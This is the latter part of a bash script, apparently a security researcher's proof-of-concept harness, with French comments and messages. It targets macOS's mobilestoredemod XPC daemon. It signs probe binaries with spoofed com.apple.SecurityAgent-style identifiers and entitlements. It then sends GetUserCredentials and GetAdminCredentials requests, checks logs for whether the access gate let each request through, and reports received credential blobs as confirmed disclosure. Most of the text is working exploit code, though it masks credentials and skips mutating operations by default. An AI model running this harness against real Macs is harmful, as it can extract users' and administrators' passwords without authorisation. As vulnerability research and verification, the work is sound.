    V_NAME+=("$1"); V_ID+=("$2"); V_ENT+=("$3")
}

add_variant raw        ""                                         "none"
add_variant plain      "com.example.msdprobe"                     "none"
add_variant ent-false  "com.example.msdprobe"                     "false"
add_variant ent-true   "com.example.msdprobe"                     "true"
add_variant ent-manage "com.example.msdprobe"                     "manage"
add_variant ent-userkc "com.example.msdprobe"                     "userkc"
add_variant ent-secp   "com.example.msdprobe"                     "secplugin"
add_variant ent-keych  "com.example.msdprobe"                     "keychain"
add_variant sa-none    "com.apple.SecurityAgent"                  "none"
add_variant sa-false   "com.apple.SecurityAgent"                  "false"
add_variant sa-manage  "com.apple.SecurityAgent"                  "manage"
add_variant sa-helper  "com.apple.SecurityAgentHelper"            "none"
add_variant sa-mid     "com.example.com.apple.SecurityAgent.probe" "none"
add_variant sa-x       "com.apple.SecurityAgentX"                 "none"
add_variant sa-lower   "com.apple.securityagent"                  "none"

for _i in "${!V_NAME[@]}"; do
    _name="${V_NAME[$_i]}"; _id="${V_ID[$_i]}"; _spec="${V_ENT[$_i]}"
    _bin="$WORKDIR/bin/probe_$_name"
    V_STATUS[$_i]="INIT"; V_SELFID[$_i]="-"; V_SELFENT[$_i]="-"; V_CS[$_i]="-"

    if ! cp "$WORKDIR/probe" "$_bin"; then
        V_STATUS[$_i]="COPY_FAIL"
        say "  [VAR] $_name : ECHEC copie"
        continue
    fi
    chmod 755 "$_bin"

    _sign_err="$WORKDIR/out/sign_$_name.err"
    if [ "$_name" != "raw" ]; then
        if [ "$_spec" = "none" ]; then
            codesign --force --sign - --identifier "$_id" "$_bin" > /dev/null 2> "$_sign_err"
            _src=$?
        else
            _entplist="$WORKDIR/ents/$_spec.plist"
            gen_ent "$_spec" "$_entplist"
            codesign --force --sign - --identifier "$_id" --entitlements "$_entplist" "$_bin" > /dev/null 2> "$_sign_err"
            _src=$?
        fi
        if [ "$_src" -ne 0 ]; then
            V_STATUS[$_i]="SIGN_FAIL"
            say "  [VAR] $_name : ECHEC codesign ($(head -1 "$_sign_err" 2>/dev/null))"
            continue
        fi
    fi

    codesign -dvvv "$_bin" > "$WORKDIR/out/codesign_$_name.txt" 2>&1
    _csid="$(grep -m1 '^Identifier=' "$WORKDIR/out/codesign_$_name.txt" | cut -d= -f2-)"

    "$_bin" --self-id > "$WORKDIR/out/selfid_$_name.txt" 2>&1
    _rc=$?
    if [ "$_rc" -ne 0 ] || ! grep -q '^SELF_IDENTIFIER ' "$WORKDIR/out/selfid_$_name.txt"; then
        V_STATUS[$_i]="BROKEN"
        say "  [VAR] $_name : --self-id a echoue (rc=$_rc) - binaire tue par AMFI ? : $(head -1 "$WORKDIR/out/selfid_$_name.txt" 2>/dev/null)"
        continue
    fi

    _selfid="$(grep -m1 '^SELF_IDENTIFIER ' "$WORKDIR/out/selfid_$_name.txt" | cut -d' ' -f2-)"
    _ent="$(grep -m1 '^SELF_ENT com.apple.private.mobilestoredemo.enabledemo ' "$WORKDIR/out/selfid_$_name.txt" \
            | sed 's/^SELF_ENT com.apple.private.mobilestoredemo.enabledemo //')"
    _csf="$(grep -m1 '^CS_FLAGS ' "$WORKDIR/out/selfid_$_name.txt" | cut -d' ' -f2-)"
    _csn="$(grep -m1 '^CS_FLAGS ' "$WORKDIR/out/selfid_$_name.txt" | cut -d' ' -f3-)"
    V_STATUS[$_i]="OK"
    V_SELFID[$_i]="$_selfid"
    V_SELFENT[$_i]="${_ent:-?}"
    V_CS[$_i]="${_csf:-?} ${_csn:-}"

    say "  [VAR] $_name : id demande=${_id:-<auto>} | codesign=${_csid:-?} | SecTask=${_selfid} | enabledemo=${_ent:-?} | cs=${_csf:-?} ${_csn:-}"
    if [ "$_name" != "raw" ] && [ "$_selfid" != "$_id" ]; then
        say "        ATTENTION : SecTaskCopySigningIdentifier renvoie '$_selfid' au lieu de '$_id'"
    fi
done

# Matrice : variante|operation|gate attendu (PASS ou DENY)
# PASS = le gate doit accepter (log "Received an operation request: <op>").
# DENY = le gate doit refuser (aucun log de traitement, aucune reply).
CASE_SPECS=(
    "raw|GetUserCredentials|DENY"
    "raw|SaveCredentials|DENY"
    "plain|GetUserCredentials|DENY"
    "plain|SaveCredentials|DENY"
    "ent-false|GetUserCredentials|DENY"
    "ent-false|SaveCredentials|DENY"
    "ent-true|GetUserCredentials|DENY"
    "ent-true|SaveCredentials|DENY"
    "ent-manage|GetUserCredentials|DENY"
    "ent-manage|SaveCredentials|DENY"
    "ent-userkc|GetUserCredentials|PASS"
    "ent-userkc|GetAdminCredentials|PASS"
    "ent-userkc|SaveCredentials|DENY"
    "ent-keych|SaveCredentials|PASS"
    "ent-keych|GetUserCredentials|DENY"
    "ent-secp|GetUserCredentials|DENY"
    "ent-secp|SetupUserVolume|PASS"
    "ent-secp|UserHomeSnapshotRevert|PASS"
    "sa-none|GetUserCredentials|PASS"
    "sa-none|GetAdminCredentials|PASS"
    "sa-none|SaveCredentials|DENY"
    "sa-none|SetupUserVolume|PASS"
    "sa-none|UserHomeSnapshotRevert|PASS"
    "sa-false|GetUserCredentials|PASS"
    "sa-false|SaveCredentials|DENY"
    "sa-manage|GetUserCredentials|PASS"
    "sa-manage|SaveCredentials|DENY"
    "sa-helper|GetUserCredentials|PASS"
    "sa-helper|SaveCredentials|DENY"
    "sa-mid|GetUserCredentials|PASS"
    "sa-mid|SaveCredentials|DENY"
    "sa-x|GetUserCredentials|PASS"
    "sa-x|SaveCredentials|DENY"
    "sa-lower|GetUserCredentials|DENY"
    "sa-lower|SaveCredentials|DENY"
)

is_mutating() {
    case "$1" in SetupUserVolume|UserHomeSnapshotRevert) return 0 ;; esac
    return 1
}

timeout_for_op() {
    case "$1" in
        GetUserCredentials|GetAdminCredentials) echo 5 ;;
        SaveCredentials) echo 10 ;;
        SetupUserVolume) echo 30 ;;
        UserHomeSnapshotRevert) echo 60 ;;
        *) echo 5 ;;
    esac
}

op_selected() {
    if [ -z "$OP_FILTER" ]; then return 0; fi
    case ",$OP_FILTER," in
        *",$1,"*) return 0 ;;
    esac
    return 1
}

variant_index() {
    local i=0 n=${#V_NAME[@]}
    while [ "$i" -lt "$n" ]; do
        if [ "${V_NAME[$i]}" = "$1" ]; then printf '%s' "$i"; return 0; fi
        i=$((i + 1))
    done
    return 1
}

record_result() {
    R_NUM+=("$1"); R_VARIANT+=("$2"); R_OP+=("$3"); R_EXPECT+=("$4")
    R_OBSERVED+=("$5"); R_VERDICT+=("$6"); R_NOTE+=("$7")
    case "$6" in
        CONFORME) N_CONFORME=$((N_CONFORME + 1)) ;;
        ECART)    N_ECART=$((N_ECART + 1)) ;;
        INDET)    N_INDET=$((N_INDET + 1)) ;;
        ERREUR)   N_ERROR=$((N_ERROR + 1)) ;;
        SKIP)     N_SKIP=$((N_SKIP + 1)) ;;
    esac
}

SERVICE_DOWN=0

run_case() {
    local num="$1" variant="$2" op="$3" expected="$4"
    local cid vi vid vent
    cid="$(printf '%02d' "$num")"
    vi="$(variant_index "$variant")" || {
        say "[$cid] $variant / $op : ERREUR variante inconnue"
        record_result "$cid" "$variant" "$op" "$expected" "? / erreur" "ERREUR" "variante inconnue"
        return 0
    }
    vid="${V_SELFID[$vi]:-?}"
    vent="$(ent_label "${V_ENT[$vi]}")"

    if [ "$SERVICE_DOWN" -eq 1 ]; then
        say "[$cid] $variant ($vid, $vent) / $op : ERREUR (service injoignable, cas non envoye)"
        record_result "$cid" "$variant" "$op" "$expected" "? / non_envoye" "ERREUR" "service com.apple.mobilestoredemod injoignable"
        return 0
    fi

    if is_mutating "$op" && [ "$ALLOW_MUTATING" -ne 1 ]; then
        say "[$cid] $variant ($vid, $vent) / $op : SKIP (operation mutante - --allow-mutating requis)"
        record_result "$cid" "$variant" "$op" "$expected" "SKIP" "SKIP" "operation mutante non envoyee"
        return 0
    fi

    if [ "${V_STATUS[$vi]}" != "OK" ]; then
        say "[$cid] $variant ($vid, $vent) / $op : ERREUR (variante ${V_STATUS[$vi]})"
        record_result "$cid" "$variant" "$op" "$expected" "? / variante" "ERREUR" "variante indisponible (${V_STATUS[$vi]})"
        return 0
    fi

    local bin tout
    bin="$WORKDIR/bin/probe_$variant"
    tout="$(timeout_for_op "$op")"
    if [ "$TIMEOUT_OVERRIDE" -gt 0 ]; then tout="$TIMEOUT_OVERRIDE"; fi

    # Fenetre de logs isolee : pause 2.2s, capture [t_start, t_start+2s].
    sleep 2.2
    local t_start t_end
    t_start="$(date '+%Y-%m-%d %H:%M:%S')"
    t_end="$(date -j -v+"${LOG_WINDOW_SEC}"S -f '%Y-%m-%d %H:%M:%S' "$t_start" '+%Y-%m-%d %H:%M:%S' 2>/dev/null)"
    [ -n "$t_end" ] || t_end="$t_start"

    local blobdir="$WORKDIR/blobs/case$cid"
    mkdir -p "$blobdir"
    local pout="$WORKDIR/out/case${cid}.probe.out" perr="$WORKDIR/out/case${cid}.probe.err"
    "$bin" --send "$op" --timeout "$tout" --blob-dir "$blobdir" > "$pout" 2> "$perr"
    local rc=$?

    local status
    case "$rc" in
        0) status="REPLY" ;;
        2) status="NO_REPLY" ;;
        3) status="XPC_ERROR" ;;
        *) status="PROBE_ERROR($rc)" ;;
    esac
    local pstatus_line
    pstatus_line="$(grep -m1 '^STATUS ' "$pout" 2>/dev/null)"
    [ -n "$pstatus_line" ] || pstatus_line="STATUS ? (rc=$rc)"

    local ack=""
    if [ "$status" = "REPLY" ]; then
        ack="$(grep -m1 '^KEY Acknowledged bool ' "$pout" 2>/dev/null | awk '{print $4}')"
    fi

    # Logs demod pour ce cas uniquement
    local logfile="$WORKDIR/logs/case${cid}.log" log_ok=0 logs_used=0
    if [ "$LOGS_ENABLED" -eq 1 ] && [ "$NO_LOGS" -eq 0 ]; then
        if log show --start "$t_start" --end "$t_end" --predicate "$LOG_PREDICATE" --info --debug --style compact \
                > "$logfile" 2> "$logfile.err"; then
            log_ok=1
            logs_used=1
        else
            LOGS_ENABLED=0
            say "        AVERTISSEMENT : log show a echoue pour ce cas ($(head -1 "$logfile.err" 2>/dev/null)) - logs desactives pour la suite"
        fi
    fi

    local log_op=0 log_other="" log_ent=0 log_need=0 log_sectask=0 log_req=0 log_nocred=0 log_sleep=0 log_xpcreq=0 log_savefail=0
    if [ "$log_ok" -eq 1 ]; then
        grep -Fq -- "Received an operation request: $op" "$logfile" && log_op=1
        grep -Fq -- "Received a XPC request" "$logfile" && log_xpcreq=1
        grep -Fq -- "The client does not have proper entitlement" "$logfile" && log_ent=1
        grep -Fq -- "Entitlements is needed" "$logfile" && log_need=1
        grep -Fq -- "Cannot create SecTask" "$logfile" && log_sectask=1
        log_other="$(grep -F -- "Received an operation request:" "$logfile" \
            | grep -Fv -- "Received an operation request: $op" \
            | head -1 | sed 's/.*Received an operation request: //' | cut -c1-40)"
        case "$op" in
            GetUserCredentials)
                grep -Fq -- "Received request to get user password." "$logfile" && log_req=1
                grep -Fq -- "Failed to retrieve user credentials." "$logfile" && log_nocred=1 ;;
            GetAdminCredentials)
                grep -Fq -- "Received request to get admin password." "$logfile" && log_req=1
                grep -Fq -- "Failed to retrieve admin credentials." "$logfile" && log_nocred=1 ;;
            SaveCredentials)
                grep -Fq -- "Received request to save user credentials." "$logfile" && log_req=1
                grep -Fq -- "Failed to save keychain item" "$logfile" && log_savefail=1 ;;
            SetupUserVolume)
                grep -Fq -- "Sleep a little longer" "$logfile" && log_sleep=1 ;;
        esac
    fi

    # Gate observe : une reply prouve que le handler a repondu (gate passe) ;
    # sinon, avec logs valides, seul le log "Received an operation request: <op>"
    # distingue gate passe / gate refuse.
    local obs_gate="UNKNOWN"
    case "$status" in
        REPLY) obs_gate="PASS" ;;
        NO_REPLY)
            if [ "$log_ok" -eq 1 ]; then
                if [ "$log_op" -eq 1 ]; then obs_gate="PASS"; else obs_gate="DENY"; fi
            fi ;;
        *) obs_gate="UNKNOWN" ;;
    esac

    local obs_str
    case "$status" in
        REPLY)     obs_str="${obs_gate} / reply" ;;
        NO_REPLY)  obs_str="${obs_gate} / no_reply" ;;
        XPC_ERROR) obs_str="? / xpc_error" ;;
        *)         obs_str="? / ${status}" ;;
    esac

    local markers=""
    if [ "$log_ok" -eq 1 ]; then
        [ "$log_op" -eq 1 ] && markers="${markers}OP,"
        [ "$log_req" -eq 1 ] && markers="${markers}REQ,"
        [ "$log_nocred" -eq 1 ] && markers="${markers}NO_ITEM,"
        [ "$log_savefail" -eq 1 ] && markers="${markers}SAVE_FAIL,"
        [ "$log_sleep" -eq 1 ] && markers="${markers}SLEEP15,"
        [ "$log_ent" -eq 1 ] && markers="${markers}DENY_ENT,"
        [ "$log_need" -eq 1 ] && markers="${markers}NEED_ENT,"
        [ "$log_sectask" -eq 1 ] && markers="${markers}NO_SECTASK,"
        [ "$log_xpcreq" -eq 1 ] && markers="${markers}XPC_REQ,"
        markers="${markers%,}"
        [ -n "$markers" ] || markers="aucun marqueur"
        [ -n "$log_other" ] && markers="${markers} (autre op dans la fenetre: ${log_other})"
    else
        markers="logs indisponibles"
    fi

    local extra=""
    case "$op" in
        SaveCredentials)
            if [ "$obs_gate" = "PASS" ]; then
                if [ "$status" = "REPLY" ]; then
                    if [ "$ack" = "false" ]; then extra="Acknowledged=false (aucune ecriture)"
                    elif [ "$ack" = "true" ]; then extra="Acknowledged=true INATTENDU"
                    else extra="reply sans Acknowledged"; fi
                else
                    extra="gate passe mais pas de reply"
                fi
            fi ;;
        GetUserCredentials|GetAdminCredentials)
            if [ "$obs_gate" = "PASS" ] && [ "$status" = "REPLY" ]; then
                local bkeys
                bkeys="$(grep '^BLOB ' "$pout" 2>/dev/null | awk '{print $2}' | tr '\n' ',')"
                if [ -n "$bkeys" ]; then extra="blob recu: ${bkeys%,}"; else extra="reply sans blob"; fi
            elif [ "$obs_gate" = "PASS" ] && [ "$status" = "NO_REPLY" ]; then
                if [ "$log_nocred" -eq 1 ]; then extra="pas de reply (item keychain absent)"
                else extra="pas de reply (item absent ou erreur)"; fi
            fi ;;
        SetupUserVolume|UserHomeSnapshotRevert)
            if [ "$obs_gate" = "PASS" ]; then
                if [ "$status" = "REPLY" ]; then
                    extra="Acknowledged=${ack:-?}"
                    [ "$log_sleep" -eq 1 ] && extra="$extra + sleep15/manageUserVolume"
                elif [ "$status" = "NO_REPLY" ]; then
                    extra="pas de reply"
                fi
            fi ;;
    esac
    if [ "$obs_gate" = "DENY" ]; then
        if [ "$status" = "REPLY" ]; then extra="reply malgre gate refuse"
        elif [ "$log_ent" -eq 1 ]; then extra="refus entitlement (log)"
        elif [ "$log_need" -eq 1 ]; then extra="entitlement requis (log)"
        elif [ "$log_sectask" -eq 1 ]; then extra="SecTask impossible (log)"
        elif [ -n "$log_other" ]; then extra="log d'une autre operation dans la fenetre"
        fi
    fi

    local verdict="INDET"
    case "$status" in
        XPC_ERROR|PROBE_ERROR*)
            verdict="ERREUR"
            [ "$status" = "XPC_ERROR" ] && SERVICE_DOWN=1 ;;
        *)
            if [ "$obs_gate" = "PASS" ]; then
                if [ "$expected" = "PASS" ]; then verdict="CONFORME"; else verdict="ECART"; fi
            elif [ "$obs_gate" = "DENY" ]; then
                if [ "$expected" = "DENY" ]; then verdict="CONFORME"; else verdict="ECART"; fi
            else
                verdict="INDET"
            fi ;;
    esac

    # SaveCredentials sans blob : si le gate passe, la reply Acknowledged=false
    # est attendue (aucune ecriture) ; toute autre issue est un ecart.
    if [ "$op" = "SaveCredentials" ] && [ "$obs_gate" = "PASS" ]; then
        if [ "$status" = "NO_REPLY" ] || [ "$ack" = "true" ]; then
            verdict="ECART"
        fi
    fi

    local note="$extra"
    if [ -n "$note" ]; then note="$note | "; fi
    note="${note}logs: $markers"

    say "[$cid] $variant ($vid, $vent) / $op : attendu=$expected observe=$obs_str verdict=$verdict"
    say "      probe: $pstatus_line"
    [ -n "$ack" ] && say "      reply: Acknowledged=$ack"
    if [ -s "$perr" ]; then say "      stderr: $(head -1 "$perr")"; fi
    say "      logs : $markers"
    [ -n "$extra" ] && say "      info : $extra"
    if [ -n "$(grep '^BLOB ' "$pout" 2>/dev/null)" ]; then
        local _blob
        for _blob in "$blobdir"/*.plist; do
            [ -f "$_blob" ] || continue
            say "      blob $(basename "$_blob") :"
            if [ "$REVEAL" -eq 1 ]; then
                plutil -p "$_blob" 2>&1 | head -40 | sed 's/^/        /'
            else
                plutil -p "$_blob" 2>&1 | sed -E 's/(=>[[:space:]]*)"[^"]*"/\1"<masque>"/g' | head -40 | sed 's/^/        /'
            fi
        done
    fi

    record_result "$cid" "$variant" "$op" "$expected" "$obs_str" "$verdict" "$note"
}
section "7. EXECUTION DES CAS"
if [ "$ALLOW_MUTATING" -eq 0 ]; then
    say "Operations mutantes (SetupUserVolume, UserHomeSnapshotRevert) : SKIP tant que --allow-mutating n'est pas passe."
else
    say "ATTENTION : --allow-mutating actif - SetupUserVolume et UserHomeSnapshotRevert seront envoyes."
fi
[ "$NO_LOGS" -eq 1 ] && say "Mode --no-logs : classification limitee aux replies XPC."
say "Pause de 2.2 s entre cas + fenetre de logs isolee de ${LOG_WINDOW_SEC}s (duree estimee : 3 a 5 min)."
say ""

_num=0
for _spec in "${CASE_SPECS[@]}"; do
    _v="${_spec%%|*}"
    _rest="${_spec#*|}"
    _o="${_rest%%|*}"
    _e="${_rest#*|}"
    op_selected "$_o" || continue
    _num=$((_num + 1))
    run_case "$_num" "$_v" "$_o" "$_e"
done

section "8. RESUME"
if [ "${#R_NUM[@]}" -gt 0 ]; then
    printf '%-3s %-11s %-22s %-6s %-22s %-9s %s\n' "#" "VARIANTE" "OPERATION" "ATTENDU" "OBSERVE" "VERDICT" "NOTE"
    printf '%-3s %-11s %-22s %-6s %-22s %-9s %s\n' "---" "-----------" "----------------------" "------" "----------------------" "---------" "----"
    _j=0
    while [ "$_j" -lt "${#R_NUM[@]}" ]; do
        printf '%-3s %-11s %-22s %-6s %-22s %-9s %s\n' \
            "${R_NUM[$_j]}" "${R_VARIANT[$_j]}" "${R_OP[$_j]}" "${R_EXPECT[$_j]}" \
            "${R_OBSERVED[$_j]}" "${R_VERDICT[$_j]}" "${R_NOTE[$_j]}"
        _j=$((_j + 1))
    done
else
    say "Aucun cas execute (filtre --op trop restrictif ?)."
fi
say ""
say "Cas : CONFORME=$N_CONFORME ECART=$N_ECART INDET=$N_INDET ERREUR=$N_ERROR SKIP=$N_SKIP"
if [ "$LOGS_ENABLED" -eq 1 ]; then
    say "Logs : actifs (log show par cas)"
else
    say "Logs : indisponibles ou desactives"
fi

section "9. INTERPRETATION"
SA_TOT=0; SA_OK=0; SA_ECART=0; SA_INDET=0; SA_ERR=0
SA_SAVE_TOT=0; SA_SAVE_OK=0; BLOB_RECEIVED=0; N_ECART_LISTED=0
_j=0
while [ "$_j" -lt "${#R_NUM[@]}" ]; do
    _v="${R_VARIANT[$_j]}"; _op="${R_OP[$_j]}"; _ex="${R_EXPECT[$_j]}"; _vd="${R_VERDICT[$_j]}"
    case "${R_NOTE[$_j]}" in
        *"blob recu:"*) BLOB_RECEIVED=$((BLOB_RECEIVED + 1)) ;;
    esac
    if [ "$_vd" = "ECART" ]; then
        N_ECART_LISTED=$((N_ECART_LISTED + 1))
        say "ECART #${R_NUM[$_j]} : variante=$_v op=$_op attendu=$_ex observe=${R_OBSERVED[$_j]}"
        case "$_v" in
            sa-*)
                case "$_ex" in
                    PASS) say "  -> override SecurityAgent non applique (gate refuse) : verifier ProductName=macOS (preflight), l'identifiant reellement vu par SecTask (section 6), les logs du cas, ou un changement de version de demod." ;;
                    DENY) say "  -> le gate a accepte une operation prevue refusee pour SecurityAgent : verifier les logs ; si c'est SaveCredentials, l'impact serait plus large que prevu (ecriture keychain)." ;;
                esac ;;
            *)
                case "$_ex" in
                    PASS) say "  -> entitlement attendu non pris en compte par demod (valeur vue par SecTask, type, ou changement de version)." ;;
                    DENY) say "  -> le gate n'exige pas la capacite attendue (changement de version ou analyse a revoir)." ;;
                esac ;;
        esac
    fi
    case "$_v" in
        sa-*)
            if [ "$_vd" = "SKIP" ]; then
                :
            else
                SA_TOT=$((SA_TOT + 1))
                case "$_vd" in
                    CONFORME) SA_OK=$((SA_OK + 1)) ;;
                    ECART)    SA_ECART=$((SA_ECART + 1)) ;;
                    INDET)    SA_INDET=$((SA_INDET + 1)) ;;
                    ERREUR)   SA_ERR=$((SA_ERR + 1)) ;;
                esac
                if [ "$_op" = "SaveCredentials" ]; then
                    SA_SAVE_TOT=$((SA_SAVE_TOT + 1))
                    [ "$_vd" = "CONFORME" ] && SA_SAVE_OK=$((SA_SAVE_OK + 1))
                fi
            fi ;;
    esac
    _j=$((_j + 1))
done

say ""
say "Bypass SecurityAgent (variantes sa-*) :"
if [ "$SA_TOT" -eq 0 ]; then
    say "  aucun cas sa-* execute."
else
    say "  cas executes=$SA_TOT : CONFORME=$SA_OK ECART=$SA_ECART INDET=$SA_INDET ERREUR=$SA_ERR"
    if [ "$SA_SAVE_TOT" -gt 0 ]; then
        say "  SaveCredentials (attendu refuse au gate sous SecurityAgent) : CONFORME=$SA_SAVE_OK/$SA_SAVE_TOT"
    fi
    if [ "$SA_OK" -gt 0 ] && [ "$SA_ECART" -eq 0 ] && [ "$SA_INDET" -eq 0 ] && [ "$SA_ERR" -eq 0 ]; then
        say "  => les cas sa-* executes (hors SKIP) sont conformes a l'analyse statique : le gate traite"
        say "     l'identifiant contenant com.apple.SecurityAgent comme [SecurityPlugin, UserKeychainAccess]"
        say "     (GetUser/GetAdmin acceptes, SaveCredentials refuse ; voir SKIP pour les mutantes)."
    fi
fi
if [ "$BLOB_RECEIVED" -gt 0 ]; then
    say "  $BLOB_RECEIVED reply(s) contenaient un blob de credentials (masque sauf --reveal) : divulgation confirmee pour ces cas."
else
    say "  Aucun blob de credentials recu (items keychain absents, gate refuse, ou cas non execute)."
fi

say ""
say "Blocages / limites eventuels :"
_any=0
if [ "$SERVICE_DOWN" -eq 1 ]; then
    say "  - service com.apple.mobilestoredemod injoignable (xpc_error) : verifier le preflight ; relancer le daemon si besoin :"
    say "    sudo launchctl kickstart -k system/com.apple.mobilestoredemod"
    _any=1
fi
if [ "$N_ERROR" -gt 0 ]; then
    say "  - $N_ERROR cas en ERREUR : voir stderr/probe ci-dessus (binaire tue par AMFI, variante non signee, service indisponible)."
    _any=1
fi
_i=0
while [ "$_i" -lt "${#V_NAME[@]}" ]; do
    case "${V_STATUS[$_i]}" in
        BROKEN)
            say "  - variante ${V_NAME[$_i]} : --self-id a echoue (binaire tue par AMFI ? entitlement restreint refuse en signature ad-hoc ?)"
            _any=1 ;;
        SIGN_FAIL|COPY_FAIL)
            say "  - variante ${V_NAME[$_i]} : ${V_STATUS[$_i]}"
            _any=1 ;;
    esac
    _i=$((_i + 1))
done
if [ "$NO_LOGS" -eq 1 ]; then
    say "  - mode --no-logs : un refus de gate n'est pas distinguable d'une absence de reply (INDET)."
    _any=1
elif [ "$N_INDET" -gt 0 ]; then
    say "  - $N_INDET cas INDET : logs indisponibles ou pas de reply sans log ; relancer sans --no-logs / depuis un compte admin."
    _any=1
fi
if [ "$PF_FAIL" -gt 0 ] || [ "$PF_WARN" -gt 0 ]; then
    say "  - preflight : $PF_FAIL echec(s), $PF_WARN avertissement(s) (voir sections 0 a 5)."
    _any=1
fi
if [ "$N_SKIP" -gt 0 ]; then
    say "  - $N_SKIP cas SKIP : operations mutantes non envoyees ; relancer avec --allow-mutating pour tester"
    say "    SetupUserVolume / UserHomeSnapshotRevert (peut modifier le volume home demo)."
    _any=1
fi
if [ "$_any" -eq 0 ]; then
    say "  aucun."
fi

say ""
say "Rappel : SaveCredentials est envoye sans CredentialBlob (aucune ecriture keychain attendue) ;"
say "les operations mutantes ne sont envoyees qu'avec --allow-mutating ; le keychain custom n'est pas ouvert par le script."

EXIT_CODE=0
if [ "$N_ECART" -gt 0 ]; then
    EXIT_CODE=3
elif [ "$N_ERROR" -gt 0 ]; then
    EXIT_CODE=4
fi
say ""
say "Fin du test (v$SCRIPT_VERSION) - code de sortie $EXIT_CODE"
exit "$EXIT_CODE"
